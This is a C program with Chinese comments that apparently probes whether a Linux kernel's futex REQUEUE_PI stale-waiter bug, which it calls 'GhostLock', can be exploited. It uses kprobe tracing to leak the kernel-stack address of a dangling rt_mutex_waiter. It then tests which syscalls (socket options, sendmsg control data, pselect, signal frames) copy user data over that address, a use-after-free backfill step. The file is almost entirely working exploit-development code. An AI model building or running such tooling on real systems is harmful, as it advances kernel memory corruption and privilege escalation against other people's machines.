/* tr.c — 决定 GhostLock 在本内核能否回填的陈旧 waiter
 *
 * guest：nokaslr + 裸启动（无 SELinux）⇒ 可自由用 kprobe events 读内核地址。
 * 步骤：
 *   1) A(op=11, 无超时) 挂起；main 确认挂上后 CMP_REQUEUE_PI(Af→Bf)
 *      → 由 g_tb 打印 wt= （A 内核栈上那个 rt_mutex_waiter 的绝对地址 W）
 *   2) main UNLOCK_PI(Bf) 让 A 正常返回（此时 B 树上的节点已随返回失效）
 *   3) A 依次做一组“用户数据拷进内核栈”的系统调用，g_cp 打印全部 (d,n)
 *   4) 判据：存在某次拷贝使 [d, d+n) 覆盖 [W, W+0x58) ⇒ 回填可行；否则本内核判死
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define O_LOCK_PI 6
#define O_UNLOCK_PI 7
#define O_WAIT_REQ 11
#define O_CMP_REQ 12
#define O_PRIV 128u

static int fx(void *u, int op, int v, void *to, void *u2, int v3) {
    return (int)syscall(SYS_futex, u, op | O_PRIV, v, to, u2, v3);
}
static int mytid(void) { return (int)syscall(SYS_gettid); }
static uint32_t Af[16], Bf[16], Xf[16];
static volatile int a_tid, c_tid, a_park_in, a_back, hang_flag;
static const char *TR = "/sys/kernel/debug/tracing/";

static int wf(const char *rel, const char *s) {
    char p[256];
    snprintf(p, sizeof p, "%s%s", TR, rel);
    int f = open(p, O_WRONLY, 0644);
    if (f < 0) { printf("  [!] %s errno=%d\n", rel, errno); return -1; }
    ssize_t n = write(f, s, strlen(s));
    close(f);
    if (n < 0) printf("  [!] write %s errno=%d\n", rel, errno);
    return (int)n;
}
static void *reader(void *x) {
    (void)x;
    int f = open("/sys/kernel/debug/tracing/trace_pipe", O_RDONLY);
    if (f < 0) { printf("  [!] trace_pipe errno=%d\n", errno); return NULL; }
    char buf[16384];
    while (1) {
        ssize_t n = read(f, buf, sizeof buf - 1);
        if (n <= 0) { usleep(30000); continue; }
        buf[n] = 0;
        char *s = buf, *e;
        while ((e = strchr(s, '\n'))) {
            *e = 0;
            if (strstr(s, "g_")) {
                char *g = strstr(s, "g_");
                /* 归因关键：把 comm-PID 一起打出来 */
                char *cp = strstr(s, ": ");
                char tag[40] = "?";
                if (cp) { char *st = cp - 1; while (st > s && *(st-1) != ' ') st--; snprintf(tag,40,"%.*s",(int)(cp-st),st); }
                printf("  T|%-14s %s\n", tag, g);
                fflush(stdout);
            }
            s = e + 1;
        }
    }
    return NULL;
}
static void hdl(int sg) { (void)sg; }

static void *threadA(void *x) {
    (void)x;
    a_tid = mytid();
    (void)0;
    printf("  [A] LOCK_PI(Xf) Bf=%p W ok tid=%d\n",(void*)0,a_tid); fflush(stdout);
    usleep(150000);
    a_park_in = 1;
    errno = 0;
    int r = fx(&Af[0], O_WAIT_REQ, 0, NULL, &Bf[0], 0);
    int e = errno;
    printf("  [A] WAIT_REQUEUE_PI 返回 %d errno=%d (%s)\n", r, e, strerror(e));
    a_back = 1;
    fflush(stdout);
    usleep(150000);

    printf("  [A] ---- 开始候选回填（每次打印标签，便于把 g_cp 归到具体调用）----\n");
    fflush(stdout);
    int u = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in sa = { .sin_family = AF_INET, .sin_port = htons(5599),
                              .sin_addr.s_addr = htonl(0x7f000001) };
    bind(u, (void *)&sa, sizeof sa);
    static unsigned char big[1600];
    for (size_t i = 0; i < sizeof big; i++) big[i] = (unsigned char)(0x10 + (i & 0x3f));

#define MARK(t) do { printf("  [A] >> %s\n", t); fflush(stdout); } while (0)
    MARK("IP_OPTIONS(44)");
    struct { uint8_t code, pad; uint16_t off; uint8_t d[64]; } iopt;
    memset(&iopt, 0, sizeof iopt); iopt.code = 0x83; iopt.off = 4;
    memcpy(iopt.d, big, 44);
    setsockopt(u, 0, 1, &iopt, sizeof iopt);

    MARK("IP_MSFILTER");
    struct { uint32_t ifidx; uint32_t mode; uint32_t nsrc; uint32_t gs[2]; uint32_t a[16]; } msf;
    memset(&msf, 0, sizeof msf); msf.ifidx = 1; msf.mode = 1; msf.nsrc = 8;
    for (int i = 0; i < 16; i++) msf.a[i] = 0x0100007f + i;
    setsockopt(u, 0, 32 /*IP_MSFILTER*/, &msf, sizeof msf);

    MARK("MCAST_BLOCK_SOURCE");
    struct { unsigned ifi; struct sockaddr_storage g, s; } mr;
    memset(&mr, 0, sizeof mr); mr.ifi = 1;
    mr.g.ss_family = mr.s.ss_family = AF_INET;
    setsockopt(u, 0, 43, &mr, sizeof mr);

    MARK("MCAST_JOIN_GROUP");
    struct group_req gr; memset(&gr, 0, sizeof gr);
    gr.gr_interface = 1; gr.gr_group.ss_family = AF_INET;
    setsockopt(u, 0, 35 /*MCAST_JOIN_GROUP*/, &gr, sizeof gr);

    MARK("IPSEC_XFRM-ish: setsockopt(SO_BINDTODEVICE)");
    setsockopt(u, 1, 25 /*SO_BINDTODEVICE*/, "lo", 3);

    MARK("IP_OPTIONS 200B");
    static unsigned char i2[220];
    i2[0] = 0x83; *(uint16_t *)(i2 + 2) = 4;
    memcpy(i2 + 4, big, 200);
    setsockopt(u, 0, 1, i2, sizeof(i2) < 44 ? 44 : sizeof i2);

    MARK("sendmsg cmsg 640B");
    {   char cbuf[640]; memset(cbuf, 0x41, sizeof cbuf);
        struct cmsghdr *cm = (void *)cbuf;
        cm->cmsg_len = 16; cm->cmsg_level = 0; cm->cmsg_type = 1; /* SCM_RIGHTS-ish */
        struct iovec iv = { (void *)"hi", 2 };
        struct msghdr mh; memset(&mh, 0, sizeof mh);
        mh.msg_iov = &iv; mh.msg_iovlen = 1; mh.msg_control = cbuf; mh.msg_controllen = sizeof cbuf;
        mh.msg_name = &sa; mh.msg_namelen = sizeof sa;
        sendmsg(u, &mh, 0);
    }
    MARK("pselect nfds=1024");
    {   unsigned long set[16]; for (int i = 0; i < 16; i++) set[i] = 0x5555555555555555UL;
        struct timespec z = { 0, 0 };
        syscall(SYS_pselect6, 1024, set, set + 4, set + 8, &z, NULL, 0);
    }
    MARK("pselect nfds=64 (最深候选之一)");
    {   fd_set rs, ws, es; FD_ZERO(&rs); FD_ZERO(&ws); FD_ZERO(&es);
        FD_SET(0, &rs);
        struct timespec z = { 0, 0 };
        syscall(SYS_pselect6, 64, &rs, &ws, &es, &z, NULL);
    }
    MARK("raise(SIGUSR2) → 信号帧往返");
    raise(SIGUSR2);
    MARK("候选结束");
    for (;;) pause();
    return NULL;
}
static void *threadC(void *x) {
    (void)x;
    c_tid = mytid();
    fx(&Bf[0], O_LOCK_PI, c_tid, NULL, NULL, 0);
    usleep(120000);
    hang_flag = 1;
    fx(&Xf[0], O_LOCK_PI, c_tid, NULL, NULL, 0);   /* 阻塞在 A 持有的 Xf 上 */
    for (;;) pause();
    return NULL;
}
int main(void) {
    mkdir("/sys/kernel/debug", 0755); mkdir("/proc", 0755);
    mount("none", "/sys/kernel/debug", "debugfs", 0, NULL);
    mount("proc", "/proc", "proc", 0, NULL);
    struct sigaction sa; memset(&sa, 0, sizeof sa);
    sa.sa_handler = hdl; sigaction(SIGUSR1, &sa, NULL); sigaction(SIGUSR2, &sa, NULL);

    wf("kprobe_events", "\n");
    wf("kprobe_events", "p:g_tb task_blocks_on_rt_mutex t=%x0 wt=%x1\n");
    wf("kprobe_events", "p:g_rem remove_waiter t=%x0 w=%x1\n");
    wf("kprobe_events", "p:g_cp __arch_copy_from_user d=%x0 src=%x1 n=%x2\n");
    wf("events/kprobes/g_tb/enable", "1\n");
    wf("events/kprobes/g_rem/enable", "1\n");
    wf("events/kprobes/g_cp/filter", "n <= 0x48\n");
    wf("events/kprobes/g_cp/enable", "1\n");

    pthread_t rd, ta, tc;
    pthread_create(&rd, NULL, reader, NULL);
    int lf = open("/dev/null", O_RDONLY); (void)lf;
    pthread_create(&ta, NULL, threadA, NULL);
    while (!a_park_in) usleep(10000);
    usleep(200000);
    fx(&Bf[0], O_LOCK_PI, mytid(), NULL, NULL, 0);   /* main 持有 pivot */
    printf("  [main] LOCK_PI(Bf) Bf=0x%x\n", Bf[0]); fflush(stdout);
    usleep(200000);

    printf("\n  [main] 先让 A 拿到 Xf（C 阻塞其上），再 requeue：\n");
    errno = 0;
    int q = fx(&Af[0], O_CMP_REQ, 1, (void *)1, &Bf[0], 0);
    printf("  [main] CMP_REQUEUE_PI -> %d errno=%d (%s)  <== >=1 才算真挂上节点\n", q, errno, strerror(errno));
    fflush(stdout);
    usleep(300000);
    errno = 0;
    int ul2 = fx(&Bf[0], O_UNLOCK_PI, 0, NULL, NULL, 0);
    printf("  [main] UNLOCK_PI(Bf) -> %d errno=%d  <== 放 A 回来\n", ul2, errno);
    long tk = syscall(SYS_tgkill, syscall(SYS_getpid), a_tid, SIGUSR1);
    printf("  [main] early tgkill(A) -> %ld errno=%d  <== #444 的手法：让 A 带着悬挂节点返回\n", tk, errno);
    for (int i = 0; i < 40 && !a_back; i++) usleep(100000);
    printf("  [main] a_back=%d\n", a_back);
    usleep(400000);
    printf("  [main] 记录上面 g_tb/g_rem 的 wt=/w= 即为 W\n");
    errno = 0;
    int ul = fx(&Bf[0], O_UNLOCK_PI, 0, NULL, NULL, 0);
    printf("  [main] UNLOCK_PI(Bf) -> %d errno=%d\n", ul, errno);
    for (int i = 0; i < 40 && !a_back; i++) usleep(100000);
    usleep(1500000);
    printf("\n  [main] 判据：把 g_tb 的 wt= 与各 g_cp 的 d/n 对照（见上）\n");
    fflush(stdout); sync();
    for (volatile long i = 0;; i++);
    return 0;
}
